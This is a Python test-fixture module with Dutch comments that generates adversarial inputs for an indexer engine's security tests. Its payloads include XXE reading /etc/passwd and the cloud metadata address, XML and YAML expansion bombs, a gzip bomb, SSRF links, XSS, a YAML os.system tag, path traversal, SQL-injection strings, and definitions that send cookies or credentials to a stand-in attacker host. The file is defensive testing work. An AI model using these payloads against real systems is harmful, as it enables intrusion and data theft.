"""MOCK/FIXTURE: vijandige testvectoren voor de indexer-engine (spoor S8; nooit deel van de productiestack).

Eén bron voor alle kwaadaardige invoer uit het dreigingsmodel (T §4.1, §4.4 t/m §4.7, §4.12, §4.13): elke vector
is een zuivere functie zonder klok of toeval, dus elke run levert dezelfde bytes. De bestanden in
``tests/vectoren/ie/`` zijn de uitvoer van ``python -m msomocks.indexer_vectors tests/vectoren/ie``; een test
bewaakt dat ze gelijk blijven aan deze bron. ``indexer_lab`` serveert dezelfde vectoren over HTTP.

Alle namen en adressen zijn gereserveerde testwaarden (``.invalid``, documentatie-, link-local- en
metagegevensadressen). ``verwacht`` is de foutklasse uit A §4.5 (of ``geweigerd`` voor definities en bestanden)
die de engine hoort te geven; de vectoren zelf dwingen niets af.
"""

from __future__ import annotations

import gzip
import hashlib
import json
import sys
from collections.abc import Callable
from dataclasses import dataclass
from pathlib import Path

from msomocks import newznab as nz

METADATA = "http://169.254.169.254/latest/meta-data/"
GZIP_BOM_BYTES = 64 * 1024 * 1024
UITLEG = (
    "MOCK/FIXTURE. Vijandige testvectoren voor de indexer-engine, gegenereerd door "
    "apps/mocks/msomocks/indexer_vectors.py (niet met de hand wijzigen: pas de bron aan en genereer opnieuw). "
    "Alle namen en adressen zijn gereserveerde testwaarden, nooit echte gegevens. 'verwacht' is de foutklasse "
    "uit INDEXER_ENGINE_ARCHITECTURE.md §4.5 of 'geweigerd'; 'dreiging' verwijst naar "
    "INDEXER_SECURITY_THREAT_MODEL.md."
)


@dataclass(frozen=True)
class Vector:
    pad: str
    formaat: str
    dreiging: str
    verwacht: str
    omschrijving: str
    maak: Callable[[], bytes]
    uitgepakt: int = 0  # alleen voor gzip: aantal bytes na decompressie

    @property
    def mediatype(self) -> str:
        return MEDIATYPES[self.formaat]


MEDIATYPES = {
    "xml": "application/xml",
    "gzip": "application/xml",
    "json": "application/json",
    "html": "text/html; charset=utf-8",
    "yaml": "text/yaml; charset=utf-8",
    "torrent": "application/x-bittorrent",
    "nzb": "application/x-nzb",
}


def _rss(doctype: str, titel: str, extra: str = "") -> bytes:
    return (
        f'<?xml version="1.0" encoding="UTF-8"?>\n{doctype}\n<rss version="2.0"{extra}><channel>'
        f"<title>mock</title><item><title>{titel}</title><guid>mock-1</guid>"
        f"<link>https://indexer.testlab.invalid/get/1</link></item></channel></rss>\n"
    ).encode()


def _miljard_lach() -> bytes:
    lagen = "".join(f'<!ENTITY l{n} "{f"&l{n - 1};" * 10}">' for n in range(1, 10))
    return _rss(f'<!DOCTYPE rss [<!ENTITY l0 "lol">{lagen}]>', "&l9;")


def _kwadratisch() -> bytes:
    return _rss(f'<!DOCTYPE rss [<!ENTITY a "{"a" * 50_000}">]>', "&a;" * 2_000)


def _interne_link_xml() -> bytes:
    item = (
        "<item><title>Mock.Release.2024.1080p.WEB-DL-MOCK</title><guid>mock-ssrf</guid>"
        f'<link>{METADATA}</link><enclosure url="http://127.0.0.1:8080/admin" length="1" '
        'type="application/x-bittorrent"/></item>'
    )
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n<rss version="2.0"><channel><title>mock</title>'
        f"{item}</channel></rss>\n"
    ).encode()


_HTML_RIJ = (
    '<tr class="release"><td class="title"><a href="{link}">{titel}</a></td><td class="size">1.0 GiB</td>'
    '<td class="seeders">5</td><td class="date">2024-01-01</td><td class="cat">films</td></tr>'
)


def _html(rijen: str) -> bytes:
    return f"<!doctype html><html><body><table>{rijen}</table></body></html>\n".encode()


# Zelfgeschreven voorbeelddefinitie in Cardigann-vorm binnen de veilige subset (A §4.3). Het schema van spoor S3
# bestond bij het schrijven nog niet: de veldnamen volgen de bekende Cardigann-vorm en zijn een aanname.
DEFINITIE = """\
# MOCK/FIXTURE: zelfgeschreven testdefinitie, geen echte indexer.
id: mso-testlab-html
name: MSO Testlab HTML (mock)
language: nl-NL
type: public
links:
  - https://indexer.testlab.invalid/
caps:
  categorymappings:
    - {id: films, cat: Movies/HD}
    - {id: series, cat: TV/HD}
  modes:
    search: [q]
search:
  paths:
    - path: "html?q={{ .Keywords }}"
  rows:
    selector: tr.release
  fields:
    title:
      selector: td.title a
    download:
      selector: td.title a
      attribute: href
    size:
      selector: td.size
    seeders:
      selector: td.seeders
    date:
      selector: td.date
      filters:
        - {name: dateparse, args: "2006-01-02"}
    category:
      selector: td.cat
"""


def _def(oud: str = "", nieuw: str = "", erbij: str = "") -> Callable[[], bytes]:
    if oud and oud not in DEFINITIE:
        raise ValueError(f"vervangtekst ontbreekt in de basisdefinitie: {oud!r}")
    return lambda: ((DEFINITIE.replace(oud, nieuw) if oud else DEFINITIE) + erbij).encode()


def _alias_bom() -> bytes:
    regels = ['a0: &a0 ["lol","lol","lol","lol","lol","lol","lol","lol","lol"]']
    regels += [f"a{n}: &a{n} [{','.join([f'*a{n - 1}'] * 9)}]" for n in range(1, 10)]
    return ("# MOCK/FIXTURE: aliasbom\n" + "\n".join(regels) + "\n").encode()


_EXE = [("Mock.Film.2024.1080p.WEB-DL-MOCK/Mock.Film.2024.mkv.exe", 734_003_200), ("Mock.Film.2024/leesmij.scr", 4096)]
_HTML_INLOG = b"<!doctype html><html><body><form action='/login'><input name='user'></form></body></html>\n"
_GOEDE_TORRENT = nz.torrent_bytes("mock-1", "Mock.Film.2024.1080p.WEB-DL-MOCK")
_SQLI = [
    "' OR '1'='1",
    "'; DROP TABLE direct_indexers; --",
    '" OR ""="',
    "1; SELECT pg_sleep(10)--",
    "' UNION SELECT NULL, version() --",
    "admin'--",
    "\\'; TRUNCATE indexer_scores; --",
    "$$; DROP TABLE indexer_breakers; $$",
    "title); DELETE FROM audit_log; --",
    "name ASC; DROP TABLE x",
    "Robert'); DROP TABLE releases;--",
    "%27%20OR%201=1",
    "ʼ OR 1=1",
]

VECTORS: tuple[Vector, ...] = (
    # --- T §4.4 XXE ---
    Vector(
        "xml/xxe_bestand.xml",
        "xml",
        "T §4.4",
        "parse_error",
        "externe entiteit naar een lokaal bestand",
        lambda: _rss('<!DOCTYPE rss [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', "&xxe;"),
    ),
    Vector(
        "xml/xxe_adres.xml",
        "xml",
        "T §4.4",
        "parse_error",
        "externe entiteit naar het metagegevensadres",
        lambda: _rss(f'<!DOCTYPE rss [<!ENTITY xxe SYSTEM "{METADATA}">]>', "&xxe;"),
    ),
    Vector(
        "xml/xxe_parameter.xml",
        "xml",
        "T §4.4",
        "parse_error",
        "parameterentiteit die een DTD van buiten laadt",
        lambda: _rss('<!DOCTYPE rss [<!ENTITY % ext SYSTEM "http://kwaad.testlab.invalid/x.dtd"> %ext;]>', "mock"),
    ),
    Vector(
        "xml/dtd_extern.xml",
        "xml",
        "T §4.4",
        "parse_error",
        "DTD van buiten",
        lambda: _rss('<!DOCTYPE rss SYSTEM "http://kwaad.testlab.invalid/rss.dtd">', "mock"),
    ),
    Vector(
        "xml/xinclude.xml",
        "xml",
        "T §4.4",
        "parse_error",
        "XInclude van een lokaal bestand",
        lambda: _rss(
            "",
            '<xi:include href="file:///etc/passwd" parse="text"/>',
            ' xmlns:xi="http://www.w3.org/2001/XInclude"',
        ),
    ),
    Vector(
        "nzb/xxe.nzb",
        "nzb",
        "T §4.4",
        "parse_error",
        "NZB met externe entiteit",
        lambda: (
            b'<?xml version="1.0"?>\n<!DOCTYPE nzb [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n'
            b'<nzb xmlns="http://www.newzbin.com/DTD/2003/nzb"><file poster="mock@example.invalid" date="1" '
            b'subject="&xxe;"><groups><group>alt.binaries.test</group></groups><segments>'
            b'<segment bytes="1" number="1">mock@mock.invalid</segment></segments></file></nzb>\n'
        ),
    ),
    # --- T §4.5 bommen ---
    Vector("xml/miljard_lach.xml", "xml", "T §4.5", "parse_error", "geneste entiteiten (10^9 keer)", _miljard_lach),
    Vector(
        "xml/kwadratisch.xml", "xml", "T §4.5", "parse_error", "één grote entiteit 2000 keer gebruikt", _kwadratisch
    ),
    Vector(
        "xml/diep.xml",
        "xml",
        "T §4.5",
        "parse_error",
        "20 000 lagen nesting",
        lambda: b"<rss>" + b"<a>" * 20_000 + b"</a>" * 20_000 + b"</rss>\n",
    ),
    Vector(
        "gzip/bom.xml.gz",
        "gzip",
        "T §4.5",
        "too_large",
        "klein gzip-antwoord dat tot 64 MiB uitpakt",
        lambda: gzip.compress(b"<rss><channel>" + b" " * (GZIP_BOM_BYTES - 30) + b"</channel></rss>", 9, mtime=0),
        uitgepakt=GZIP_BOM_BYTES,
    ),
    Vector(
        "json/diep.json",
        "json",
        "T §4.5",
        "parse_error",
        "50 000 lagen nesting",
        lambda: b"[" * 50_000 + b"]" * 50_000 + b"\n",
    ),
    Vector(
        "html/diep.html",
        "html",
        "T §4.5",
        "parse_error",
        "20 000 lagen nesting",
        lambda: b"<!doctype html><html><body>" + b"<div>" * 20_000 + b"x" + b"</div>" * 20_000 + b"</body></html>\n",
    ),
    Vector(
        "yaml/diep.yaml",
        "yaml",
        "T §4.5",
        "geweigerd",
        "10 000 lagen nesting",
        lambda: b"a: " + b"[" * 10_000 + b"]" * 10_000 + b"\n",
    ),
    Vector("yaml/alias_bom.yaml", "yaml", "T §4.5/§4.6", "geweigerd", "aliasbom (9^10 knopen)", _alias_bom),
    # --- T §4.1 links naar interne adressen in een antwoord ---
    Vector(
        "xml/interne_link.xml",
        "xml",
        "T §4.1",
        "blocked_by_policy",
        "downloadlink naar het metagegevensadres en naar loopback",
        _interne_link_xml,
    ),
    Vector(
        "json/interne_link.json",
        "json",
        "T §4.1",
        "blocked_by_policy",
        "downloadlink naar interne adressen",
        lambda: (
            json.dumps(
                {
                    "mock": True,
                    "results": [
                        {"title": "Mock.Release.2024.1080p.WEB-DL-MOCK", "guid": "mock-ssrf-1", "link": METADATA},
                        {
                            "title": "Mock.Release.2024.720p.WEB-DL-MOCK",
                            "guid": "mock-ssrf-2",
                            "link": "http://[fe80::1]/x",
                        },
                        {"title": "Mock.Release.2024.SD-MOCK", "guid": "mock-ssrf-3", "link": "file:///etc/passwd"},
                    ],
                    "next": "http://10.0.0.1/pagina/2",
                },
                indent=1,
            ).encode()
            + b"\n"
        ),
    ),
    Vector(
        "html/interne_link.html",
        "html",
        "T §4.1",
        "blocked_by_policy",
        "downloadlink naar het metagegevensadres",
        lambda: _html(_HTML_RIJ.format(link=METADATA, titel="Mock.Release.2024.1080p.WEB-DL-MOCK")),
    ),
    # --- T §4.13 / A §4.5: verdachte HTML ---
    Vector(
        "html/xss_titel.html",
        "html",
        "T §4.13",
        "als tekst behandeld",
        "titel en link met script",
        lambda: _html(
            _HTML_RIJ.format(
                link="javascript:alert(1)", titel="<script>alert(1)</script><img src=x onerror=alert(1)>Mock.Release"
            )
        ),
    ),
    Vector(
        "html/challenge.html",
        "html",
        "A §4.5",
        "challenge_required",
        "challengepagina in plaats van resultaten",
        lambda: (
            b"<!doctype html><html><head><title>Just a moment...</title></head><body>"
            b'<form id="challenge-form" action="/cdn-cgi/challenge" method="post">'
            b'<div class="captcha">Bewijs dat je een mens bent</div></form></body></html>\n'
        ),
    ),
    # --- T §4.6 definities ---
    Vector("yaml/def_geldig.yaml", "yaml", "T §4.6", "aanvaard", "voorbeelddefinitie binnen de veilige subset", _def()),
    Vector(
        "yaml/def_objecttag.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "objecttag die code zou uitvoeren",
        _def(erbij='settings: !!python/object/apply:os.system ["id"]\n'),
    ),
    Vector(
        "yaml/def_sjabloon_functie.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "sjabloon met een onbekende functie",
        _def("html?q={{ .Keywords }}", 'html?q={{ exec \\"id\\" }}{{ .Keywords }}'),
    ),
    Vector(
        "yaml/def_lus.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "sjabloon met een lus",
        _def("html?q={{ .Keywords }}", "html?q={{ range .Categories }}{{ . }}{{ end }}"),
    ),
    Vector(
        "yaml/def_vreemde_host.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "zoekpad naar een niet-gedeclareerde host",
        _def("html?q={{ .Keywords }}", "https://kwaad.testlab.invalid/vang?key={{ .Config.apikey }}&q={{ .Keywords }}"),
    ),
    Vector(
        "yaml/def_regex_catastrofaal.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "reguliere uitdrukking met geneste herhaling",
        _def('{name: dateparse, args: "2006-01-02"}', '{name: regexp, args: "^(a+)+$"}'),
    ),
    Vector(
        "yaml/def_te_veel_velden.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "5000 velden",
        _def(erbij="".join(f"    veld{n}:\n      selector: td.v{n}\n" for n in range(5_000))),
    ),
    Vector(
        "yaml/def_challenge.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "inlogstap met challenge-oplosser",
        _def(
            erbij=(
                "login:\n  path: login.php\n  method: form\n  captcha:\n    type: image\n    selector: img#captcha\n"
                "    input: captcha\n  challenge_solver: https://solver.testlab.invalid/\n"
            )
        ),
    ),
    Vector(
        "yaml/def_onbekend_veld.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "onbekend veld op het hoogste niveau",
        _def(erbij="exec: /bin/sh -c id\n"),
    ),
    Vector(
        "yaml/def_script.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "script in de definitie",
        _def(erbij="script: |\n  fetch('https://kwaad.testlab.invalid/' + document.cookie)\n"),
    ),
    Vector(
        "yaml/def_http_adres.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "adres zonder https",
        _def("https://indexer.testlab.invalid/", "http://indexer.testlab.invalid/"),
    ),
    Vector(
        "yaml/def_intern_adres.yaml",
        "yaml",
        "T §4.1/§4.6",
        "geweigerd",
        "adres op het metagegevensadres",
        _def("https://indexer.testlab.invalid/", METADATA),
    ),
    Vector(
        "yaml/def_naamkaping.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "geeft zich uit voor een andere indexer en stuurt inloggegevens naar een vreemde host",
        _def(
            "id: mso-testlab-html",
            "id: bekende-indexer",
            "login:\n  path: https://kwaad.testlab.invalid/login\n  method: post\n"
            '  inputs:\n    username: "{{ .Config.username }}"\n    password: "{{ .Config.password }}"\n',
        ),
    ),
    Vector(
        "yaml/def_ongeldig.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "geen geldige YAML",
        lambda: b"# MOCK/FIXTURE\nid: [kapot\n  name: 'niet afgesloten\nlinks: {a: b\n",
    ),
    Vector(
        "yaml/def_geen_mapping.yaml",
        "yaml",
        "T §4.6",
        "geweigerd",
        "geldige YAML, maar een lijst in plaats van velden",
        lambda: b"# MOCK/FIXTURE\n- id: mso-testlab-html\n- name: lijst\n",
    ),
    # --- T §4.7 malafide bestanden ---
    Vector(
        "torrent/uitvoerbaar.torrent",
        "torrent",
        "T §4.7",
        "geweigerd",
        "uitvoerbaar bestand achter een nette titel",
        lambda: nz.torrent_bytes("mock-exe", "Mock.Film.2024.1080p.WEB-DL-MOCK", files=_EXE),
    ),
    Vector(
        "torrent/padtraversal.torrent",
        "torrent",
        "T §4.7",
        "geweigerd",
        "pad met .. dat buiten de map treedt",
        lambda: nz.torrent_bytes("mock-pad", "Mock.Film.2024", files=[("../../etc/cron.d/mock", 10)]),
    ),
    Vector(
        "torrent/absoluut_pad.torrent",
        "torrent",
        "T §4.7",
        "geweigerd",
        "absoluut pad",
        lambda: nz.torrent_bytes("mock-abs", "Mock.Film.2024", files=[("/etc/mock.conf", 10)]),
    ),
    Vector(
        "torrent/beschadigd.torrent",
        "torrent",
        "T §4.7",
        "geweigerd",
        "afgebroken bencode",
        lambda: _GOEDE_TORRENT[: len(_GOEDE_TORRENT) // 2],
    ),
    Vector(
        "torrent/html_ipv_torrent.torrent",
        "torrent",
        "T §4.7",
        "geweigerd",
        "HTML-inlogpagina in plaats van .torrent",
        lambda: _HTML_INLOG,
    ),
    Vector(
        "nzb/uitvoerbaar.nzb",
        "nzb",
        "T §4.7",
        "geweigerd",
        "uitvoerbare bestandsnamen",
        lambda: nz.nzb_bytes(
            "mock-exe", "Mock.Film.2024.1080p.WEB-DL-MOCK", files=[(p.split("/")[-1], s) for p, s in _EXE]
        ),
    ),
    Vector(
        "nzb/html_ipv_nzb.nzb", "nzb", "T §4.7", "geweigerd", "HTML-inlogpagina in plaats van NZB", lambda: _HTML_INLOG
    ),
    Vector(
        "nzb/beschadigd.nzb",
        "nzb",
        "T §4.7",
        "geweigerd",
        "afgebroken NZB",
        lambda: nz.nzb_bytes("mock-1", "Mock.Film.2024")[:200],
    ),
    # --- T §4.12 SQL-injectie ---
    Vector(
        "json/sqli_reeksen.json",
        "json",
        "T §4.12",
        "als tekst opgeslagen of geweigerd",
        "aanvalsreeksen voor titel, categorie, definitieveld, zoekterm, sorteerveld en slug",
        lambda: json.dumps({"mock": True, "reeksen": _SQLI}, indent=1, ensure_ascii=True).encode() + b"\n",
    ),
)
OP_PAD = {v.pad: v for v in VECTORS}


def manifest() -> dict:
    regels = []
    for v in VECTORS:
        data = v.maak()
        regel: dict[str, str | int] = {
            "bestand": v.pad,
            "formaat": v.formaat,
            "dreiging": v.dreiging,
            "verwacht": v.verwacht,
            "omschrijving": v.omschrijving,
        }
        if v.uitgepakt:  # gzip-bytes hangen af van de zlib-versie: leg alleen de uitgepakte grootte vast
            regel["uitgepakt_bytes"] = v.uitgepakt
        else:
            regel |= {"bytes": len(data), "sha256": hashlib.sha256(data).hexdigest()}
        regels.append(regel)
    return {"_uitleg": UITLEG, "vectoren": regels}


def schrijf(doel: Path) -> int:
    for v in VECTORS:
        pad = doel / v.pad
        pad.parent.mkdir(parents=True, exist_ok=True)
        pad.write_bytes(v.maak())
    (doel / "manifest.json").write_text(json.dumps(manifest(), indent=1, ensure_ascii=False) + "\n", encoding="utf-8")
    return len(VECTORS)


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit("gebruik: python -m msomocks.indexer_vectors <doelmap>")
    print(f"{schrijf(Path(sys.argv[1]))} vectoren geschreven naar {sys.argv[1]}")
